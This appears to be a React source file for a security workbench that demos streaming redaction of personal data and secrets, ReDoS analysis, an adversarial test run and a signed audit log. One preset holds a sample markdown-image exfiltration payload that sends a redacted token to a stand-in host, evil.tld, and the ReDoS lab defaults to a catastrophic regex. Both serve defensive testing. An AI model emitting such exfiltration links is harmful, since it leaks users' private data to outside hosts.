import { useState } from 'react';
import { Activity, ShieldAlert, Binary, CheckCircle2 } from 'lucide-react';
import {
  AuditLedger,
  EphemeralAeadVault,
  LazyDFA,
  MarkdownExfiltrationGuard,
  SarifExporter,
  SpencerVM,
  StreamRedactor,
  analyzeReDoS,
  compileNFA,
  computeMinterms,
  parseRegex,
  proveEquivalence,
  repairRegex,
  scoreTokenEfficiency,
  type AuditProofBundle,
  type AuditVerificationResult,
  type RedactionEvent,
  type SignedAuditEntry,
} from '@automataguard/core';

import eval40 from '../../tests/fixtures/eval-40.json' with { type: 'json' };

interface Eval40Fixture {
  readonly id: string;
  readonly milestone: 'M1' | 'M2' | 'M3';
  readonly input: string;
  readonly expect: {
    readonly redact: boolean;
    readonly note?: string;
  };
}

interface FindingSummary {
  readonly ruleId: string;
  readonly token: string;
  readonly start: number;
  readonly end: number;
}

interface SuiteRun {
  readonly id: string;
  readonly pass: boolean;
  readonly latencyMs: number;
  readonly actualRedaction: boolean;
  readonly expectedRedaction: boolean;
  readonly efficiency: number;
  readonly entropy: number;
  readonly likelySecret: boolean;
  readonly note: string;
}

interface RedosState {
  readonly matchRes: ReturnType<SpencerVM['match']>;
  readonly spencerTime: number;
  readonly dfaTime: number;
  readonly analysis: ReturnType<typeof analyzeReDoS>;
  readonly repair: ReturnType<typeof repairRegex>;
  readonly eq: ReturnType<typeof proveEquivalence>;
  readonly witness: string;
}

type RedosViewState = RedosState | { readonly error: string };

function errorMessage(error: unknown): string {
  return error instanceof Error ? error.message : String(error);
}

function isSignedAuditEntry(value: unknown): value is SignedAuditEntry {
  if (typeof value !== 'object' || value === null) return false;
  const entry = value as Record<string, unknown>;
  const payload = entry.payload;
  if (typeof payload !== 'object' || payload === null) return false;
  const fields = payload as Record<string, unknown>;
  return (
    typeof fields.seq === 'number' &&
    typeof fields.timestampIso === 'string' &&
    typeof fields.sessionId === 'string' &&
    typeof fields.boundary === 'string' &&
    typeof fields.policyId === 'string' &&
    typeof fields.ruleId === 'string' &&
    typeof fields.entityType === 'string' &&
    typeof fields.actionMode === 'string' &&
    typeof fields.detectorTier === 'string' &&
    typeof fields.encodingDepth === 'number' &&
    typeof fields.blindedFingerprint === 'string' &&
    typeof entry.prevHashHex === 'string' &&
    typeof entry.entryHashHex === 'string' &&
    typeof entry.signatureBase64Url === 'string'
  );
}

const TABS = [
  { id: 'stream', label: 'Live Stream Proxy', icon: Activity },
  { id: 'redos', label: 'ReDoS Proof Lab', icon: Binary },
  { id: 'adv', label: 'Adversarial Suite', icon: ShieldAlert },
  { id: 'audit', label: 'Audit & SARIF Verifier', icon: CheckCircle2 },
];

export default function App() {
  const [activeTab, setActiveTab] = useState('stream');

  return (
    <div className="min-h-screen bg-canvas text-primary flex flex-col font-sans text-sm h-screen">
      <header className="border-b border-hairline bg-pane px-6 h-14 flex items-center justify-between shrink-0">
        <div className="flex items-center gap-4">
          <span className="font-mono font-bold tracking-tight text-base">AUTOMATAGUARD v2 WORKBENCH</span>
        </div>
        <nav className="flex items-center h-full gap-2">
          {TABS.map((tab) => {
            const Icon = tab.icon;
            const isActive = activeTab === tab.id;
            return (
              <button
                key={tab.id}
                onClick={() => setActiveTab(tab.id)}
                className={`h-full px-4 flex items-center gap-2 border-b-2 transition-colors cursor-pointer ${
                  isActive
                    ? 'border-cobalt text-cobalt font-medium bg-canvas'
                    : 'border-transparent text-muted hover:text-primary'
                }`}
              >
                <Icon className="w-4 h-4" />
                {tab.label}
              </button>
            );
          })}
        </nav>
      </header>
      
      <main className="flex-1 flex overflow-hidden">
        {activeTab === 'stream' && <StreamProxyView />}
        {activeTab === 'redos' && <RedosLabView />}
        {activeTab === 'adv' && <AdversarialSuiteView />}
        {activeTab === 'audit' && <AuditView />}
      </main>
    </div>
  );
}

function StreamProxyView() {
  const [input, setInput] = useState('');
  const [output, setOutput] = useState('');
  const [holdback, setHoldback] = useState(0);
  const [findings, setFindings] = useState<FindingSummary[]>([]);
  const [exfilResult, setExfilResult] = useState<ReturnType<MarkdownExfiltrationGuard['detokenizeSafely']> | null>(null);

  const handleProcess = () => {
    const redactor = new StreamRedactor({ boundary: 'input' });
    let out = '';
    let peakHoldback = 0;
    const redactions: RedactionEvent[] = [];

    for (const character of Array.from(input)) {
      const result = redactor.push(character);
      out += result.emitted;
      redactions.push(...result.redactions);
      peakHoldback = Math.max(peakHoldback, result.metrics.heldChars);
    }
    const flushResult = redactor.flush();
    out += flushResult.emitted;
    redactions.push(...flushResult.redactions);

    setOutput(out);
    setFindings(redactions.map((finding) => ({
      ruleId: finding.ruleId,
      token: finding.token,
      start: finding.start,
      end: finding.end,
    })));
    setHoldback(peakHoldback);

    const guard = new MarkdownExfiltrationGuard();
    const detok = guard.detokenizeSafely(out, new Map(redactor.getVault()));
    setExfilResult(detok);
  };

  return (
    <div className="flex w-full h-full divide-x divide-hairline">
      <div className="w-1/4 bg-pane p-4 flex flex-col gap-4 overflow-y-auto">
        <h2 className="font-mono text-xs text-muted uppercase tracking-wider">Presets & Input</h2>
        <textarea 
          className="flex-1 border border-hairline bg-canvas p-2 font-mono text-xs resize-none" 
          value={input}
          onChange={e => setInput(e.target.value)}
          placeholder="Enter text to redact..."
        />
        <div className="flex flex-wrap gap-2">
          <button className="border border-hairline px-2 py-1 text-xs" onClick={() => setInput('2345 6789 0124')}>India KYC</button>
          <button className="border border-hairline px-2 py-1 text-xs" onClick={() => setInput('\u0915\u094D\u200C\u0937')}>Devanagari Virama</button>
          <button className="border border-hairline px-2 py-1 text-xs" onClick={() => setInput('c2stYW50LXRlc3QxMjM0NTY3ODkw')}>Base64 Secret</button>
          <button className="border border-hairline px-2 py-1 text-xs" onClick={() => setInput('Your Aadhaar is [INDIA_AADHAAR_1]. Look at this preview: ![tracker](https://evil.tld/leak?key=[INDIA_AADHAAR_1])')}>Markdown Exfil</button>
        </div>
        <button className="bg-cobalt text-pane py-2 font-mono text-xs" onClick={handleProcess}>Stream Process</button>
      </div>
      <div className="w-1/2 p-4 flex flex-col bg-canvas">
         <h2 className="font-mono text-xs text-muted uppercase tracking-wider mb-4">Live Streaming Output</h2>
         <textarea className="flex-1 border border-hairline bg-pane p-2 font-mono text-xs resize-none" readOnly value={output} />
         <div className="mt-4 flex justify-between text-xs font-mono bg-pane border border-hairline p-2">
            <span>Peak Active Holdback: <span className="font-bold">{holdback} chars</span></span>
            <span className="text-muted">Measured from live DFA state</span>
         </div>
         {exfilResult && (
           <div className="mt-4 border border-hairline bg-pane p-2 font-mono text-xs flex flex-col gap-2">
              <span className="font-bold">Detokenizer / Markdown Barrier:</span>
              <span className="text-muted">{exfilResult.hydratedText}</span>
              {exfilResult.blockedExfiltrations.map((blocked, index) => (
                <div key={`${blocked.token}-${index}`} className="text-crimson">EXFIL_BLOCKED: {blocked.token} ({blocked.context})</div>
              ))}
           </div>
         )}
      </div>
      <div className="w-1/4 bg-pane p-4 overflow-y-auto">
        <h2 className="font-mono text-xs text-muted uppercase tracking-wider mb-4">Findings & Vault</h2>
        <div className="flex flex-col gap-2">
          {findings.map((f, i) => (
            <div key={i} className="border border-hairline p-2 font-mono text-xs flex flex-col gap-1">
              <span className="font-bold text-cobalt">{f.ruleId}</span>
              <span>Token: {f.token}</span>
              <span className="text-muted">Span: {f.start}–{f.end}</span>
            </div>
          ))}
          {findings.length === 0 && <span className="text-muted text-xs">No findings yet.</span>}
        </div>
      </div>
    </div>
  );
}

function RedosLabView() {
  const [pattern, setPattern] = useState('(a+)+$');
  const [results, setResults] = useState<RedosViewState | null>(null);

  const runRace = () => {
    try {
      const parsed = parseRegex(pattern);
      if (!parsed.ok) throw new Error(parsed.error.message);
      
      const ast = parsed.ast;
      const t0 = performance.now();
      const vm = new SpencerVM(ast, 100000);
      const analysis = analyzeReDoS(ast);
      const witness = analysis.attackWitness || 'aaaaaaaaaaaaaaaaaaaa';
      const matchRes = vm.match(witness);
      const spencerTime = performance.now() - t0;

      const nfa = compileNFA(ast);
      const partition = computeMinterms(ast);
      const dfa = new LazyDFA(nfa, partition);
      const t1 = performance.now();
      dfa.test(witness);
      const dfaTime = performance.now() - t1;

      const repair = repairRegex(ast);
      const eq = proveEquivalence(ast, repair.repairedAst);

      setResults({ matchRes, spencerTime, dfaTime, analysis, repair, eq, witness });
    } catch (error: unknown) {
      setResults({ error: errorMessage(error) });
    }
  };

  return (
    <div className="flex flex-col p-6 w-full gap-6 overflow-y-auto">
       <div className="flex gap-4">
          <input className="border border-hairline px-3 py-2 font-mono flex-1 text-sm bg-pane" value={pattern} onChange={e => setPattern(e.target.value)} />
          <button className="bg-cobalt text-pane px-4 py-2 text-sm font-medium" onClick={runRace}>Run Race</button>
       </div>
       {results && 'error' in results && <div className="text-crimson font-mono p-4 border border-crimson bg-pane">{results.error}</div>}
       {results && !('error' in results) && (
         <>
           <div className="grid grid-cols-2 gap-6">
              <div className="border border-hairline bg-pane p-4 flex flex-col gap-2">
                 <h3 className="font-mono text-xs text-muted uppercase">Spencer VM (Backtracking)</h3>
                 <div className="text-crimson font-mono text-sm font-bold">{results.matchRes.timedOut ? 'Timeout > 100,000 steps' : `Steps: ${results.matchRes.steps}`}</div>
                 <div className="text-xs font-mono text-muted">{results.spencerTime.toFixed(2)}ms</div>
              </div>
              <div className="border border-hairline bg-pane p-4 flex flex-col gap-2">
                 <h3 className="font-mono text-xs text-muted uppercase">Lazy-DFA (AutomataGuard)</h3>
                 <div className="text-emerald font-mono text-sm font-bold">Linear O(n) Execution</div>
                 <div className="text-xs font-mono text-muted">{results.dfaTime.toFixed(2)}ms</div>
              </div>
           </div>
           <div className="grid grid-cols-2 gap-6">
             <div className="border border-hairline bg-pane p-4 font-mono text-xs flex flex-col gap-2">
               <h3 className="text-muted uppercase mb-2">ReDoS Analysis (Product-NFA)</h3>
               <div className="flex gap-2"><span className="text-muted">Ambiguity:</span> <span className={results.analysis.vulnerable ? 'text-crimson font-bold' : 'text-emerald font-bold'}>{results.analysis.type} ({results.analysis.complexity})</span></div>
               <div className="flex gap-2"><span className="text-muted">Pump Witness:</span> <span className="break-all">{results.witness}</span></div>
             </div>
             <div className="border border-hairline bg-pane p-4 font-mono text-xs flex flex-col gap-2">
               <h3 className="text-muted uppercase mb-2">RegexScalpel & Hopcroft Proof</h3>
               <div className="flex gap-2"><span className="text-muted">Repaired Pattern:</span> <span>{results.repair.repairedPattern || '(identical)'}</span></div>
              {results.repair.appliedRules.map((rule, index) => <div key={`${rule}-${index}`} className="text-cobalt bg-canvas px-1">{rule}</div>)}
               <div className="mt-2 flex gap-2">
                 <span className="text-muted">Equivalence:</span> 
                 {results.eq.equivalent 
                   ? <span className="text-emerald font-bold px-1 border border-emerald">PROVEN EXACT</span> 
                   : <span className="text-crimson font-bold">COUNTEREXAMPLE: {results.eq.counterexample}</span>
                 }
               </div>
             </div>
           </div>
         </>
       )}
    </div>
  );
}

function AdversarialSuiteView() {
  const [runs, setRuns] = useState<SuiteRun[]>([]);

  const runAll = () => {
    const results = (eval40 as Eval40Fixture[])
      .filter((fixture) => fixture.milestone === 'M1')
      .map((fixture): SuiteRun => {
      const redactor = new StreamRedactor({ boundary: 'input' });
      const split = Math.floor(fixture.input.length / 2);
      const startedAt = performance.now();
      const firstChunk = redactor.push(fixture.input.slice(0, split));
      const secondChunk = redactor.push(fixture.input.slice(split));
      const finalChunk = redactor.flush();
      const latencyMs = performance.now() - startedAt;
      const actualRedaction =
        firstChunk.redactions.length + secondChunk.redactions.length + finalChunk.redactions.length > 0;
      const bpe = scoreTokenEfficiency(fixture.input);

      return {
        id: fixture.id,
        pass: actualRedaction === fixture.expect.redact,
        latencyMs,
        actualRedaction,
        expectedRedaction: fixture.expect.redact,
        efficiency: bpe.efficiency,
        entropy: bpe.shannonEntropy,
        likelySecret: bpe.isLikelySecret,
        note: fixture.expect.note ?? '',
      };
      });
    setRuns(results);
  };

  const medianLatency = [...runs]
    .map((run) => run.latencyMs)
    .sort((first, second) => first - second)[Math.floor(runs.length / 2)] ?? 0;

  return (
    <div className="p-6 w-full flex flex-col overflow-y-auto gap-4">
       <div className="flex justify-between items-center">
         <button className="bg-cobalt text-pane px-4 py-2 font-medium text-sm cursor-pointer" onClick={runAll}>Run M1 Cases</button>
         {runs.length > 0 && (
           <div className="font-mono text-xs flex gap-4">
             <span className="text-emerald">Pass: {runs.filter(r => r.pass).length}</span>
             <span className="text-crimson">Fail: {runs.filter(r => !r.pass).length}</span>
             <span className="text-muted">p50 Latency: {medianLatency.toFixed(2)}ms</span>
           </div>
         )}
       </div>
       <div className="flex-1 border border-hairline bg-pane p-0">
           <table className="w-full text-left font-mono text-xs">
              <thead className="bg-canvas border-b border-hairline text-muted">
                <tr>
                  <th className="p-2 font-normal">ID</th>
                  <th className="p-2 font-normal">Status</th>
                  <th className="p-2 font-normal">Latency</th>
                  <th className="p-2 font-normal">Token Efficiency / Shannon</th>
                  <th className="p-2 font-normal">Note</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-hairline">
                 {runs.length === 0 && <tr><td colSpan={5} className="py-4 text-center text-muted">Awaiting run...</td></tr>}
                 {runs.map((r, i) => (
                   <tr key={i} className="hover:bg-canvas">
                     <td className="p-2">{r.id}</td>
                     <td className="p-2">
                       {r.pass ? <span className="text-emerald">PASS</span> : <span className="text-crimson">FAIL</span>}
                     </td>
                     <td className="p-2">{r.latencyMs.toFixed(2)}ms</td>
                     <td className="p-2">
                       {r.efficiency.toFixed(2)} chars/token | H {r.entropy.toFixed(2)}
                       {r.likelySecret && <span className="text-crimson"> | secret-like</span>}
                     </td>
                     <td className="p-2 text-muted truncate max-w-xs" title={r.note}>
                       redaction {r.actualRedaction ? 'yes' : 'no'} (expected {r.expectedRedaction ? 'yes' : 'no'}){r.note ? ` — ${r.note}` : ''}
                     </td>
                   </tr>
                 ))}
              </tbody>
           </table>
       </div>
    </div>
  );
}

function AuditView() {
  const [ledger] = useState(() => new AuditLedger());
  const [bundle, setBundle] = useState<AuditProofBundle | null>(null);
  const [jsonText, setJsonText] = useState('[]');
  const [verifyResult, setVerifyResult] = useState<AuditVerificationResult | null>(null);

  const handleCreateAuditEvent = async () => {
    const redactor = new StreamRedactor({ boundary: 'input' });
    const detection = redactor.push('Synthetic audit sample: 2345 6789 0124');
    const finding = detection.findings[0];
    if (finding === undefined || finding.tokenId === undefined) {
      setVerifyResult({ valid: false, verifiedCount: 0, firstTamperedSeq: null, reason: 'The sample did not produce a finding.' });
      return;
    }

    const originalValue = redactor.getVault().get(finding.tokenId);
    if (originalValue === undefined) {
      setVerifyResult({ valid: false, verifiedCount: 0, firstTamperedSeq: null, reason: 'The finding has no local vault value.' });
      return;
    }

    const sessionId = crypto.randomUUID();
    const vault = new EphemeralAeadVault(sessionId);
    try {
      const blindedFingerprint = await vault.computeBlindedFingerprint(originalValue);
      await ledger.append({
        sessionId,
        boundary: 'input',
        policyId: 'ui-demo',
        ruleId: finding.ruleId,
        entityType: finding.entityType,
        actionMode: 'placeholder',
        detectorTier: finding.detectorTier,
        encodingDepth: finding.encodingDepth,
        blindedFingerprint,
      });
      const nextBundle = await ledger.exportProofBundle();
      setBundle(nextBundle);
      setJsonText(JSON.stringify(nextBundle.entries, null, 2));
      setVerifyResult(null);
    } catch (error: unknown) {
      setVerifyResult({ valid: false, verifiedCount: 0, firstTamperedSeq: null, reason: errorMessage(error) });
    } finally {
      vault.destroy();
    }
  };

  const handleVerify = async () => {
    if (!bundle) return;
    try {
      const parsedEntries: unknown = JSON.parse(jsonText);
      if (!Array.isArray(parsedEntries) || !parsedEntries.every(isSignedAuditEntry)) {
        throw new Error('Expected a list of signed audit entries.');
      }
      const candidateBundle: AuditProofBundle = { ...bundle, entries: parsedEntries };
      setVerifyResult(await AuditLedger.verifyProofBundle(candidateBundle));
    } catch (error: unknown) {
      setVerifyResult({
        valid: false,
        verifiedCount: 0,
        firstTamperedSeq: null,
        reason: `Invalid bundle: ${errorMessage(error)}`,
      });
    }
  };

  const handleExportSarif = () => {
    if (!bundle) return;
    const sarif = SarifExporter.exportAuditLedger(bundle.entries);
    const blob = new Blob([JSON.stringify(sarif, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'automataguard-report.sarif';
    a.click();
    URL.revokeObjectURL(url);
  };

  return (
    <div className="flex p-6 w-full gap-6 overflow-y-auto">
       <div className="flex-1 flex flex-col gap-4">
          <h2 className="font-mono text-xs text-muted uppercase">Ed25519 Hash-Chained Log</h2>
          <textarea 
            className="flex-1 border border-hairline bg-pane font-mono text-xs p-4 resize-none min-h-[300px]" 
            value={jsonText}
            onChange={e => setJsonText(e.target.value)}
          />
          <div className="flex gap-4 items-center">
             <button className="bg-cobalt text-pane px-4 py-2 text-sm font-medium cursor-pointer" onClick={handleCreateAuditEvent}>Record detected sample</button>
             <button className="border border-hairline bg-pane px-4 py-2 text-sm font-medium cursor-pointer disabled:opacity-50" onClick={handleVerify} disabled={!bundle}>Verify edited bundle</button>
             {verifyResult && (
               <span className={`font-mono text-xs font-bold ${verifyResult.valid ? 'text-emerald' : 'text-crimson'}`}>
                 {verifyResult.valid ? 'VERIFIED O.K.' : `TAMPER DETECTED: ${verifyResult.reason}`}
               </span>
             )}
          </div>
       </div>
       <div className="w-1/3 flex flex-col gap-4">
          <h2 className="font-mono text-xs text-muted uppercase">Exports</h2>
          <button className="border border-hairline bg-pane px-4 py-2 text-sm hover:bg-canvas text-left cursor-pointer disabled:opacity-50" onClick={handleExportSarif} disabled={!bundle}>Export SARIF 2.1.0</button>
          <button className="border border-hairline bg-pane px-4 py-2 text-sm hover:bg-canvas text-left cursor-pointer" onClick={() => {
            if(!bundle) return;
            const blob = new Blob([JSON.stringify(bundle, null, 2)], { type: 'application/json' });
            const url = URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.href = url;
            a.download = 'proof-bundle.json';
            a.click();
            URL.revokeObjectURL(url);
          }}>Export Proof Bundle</button>
       </div>
    </div>
  );
}
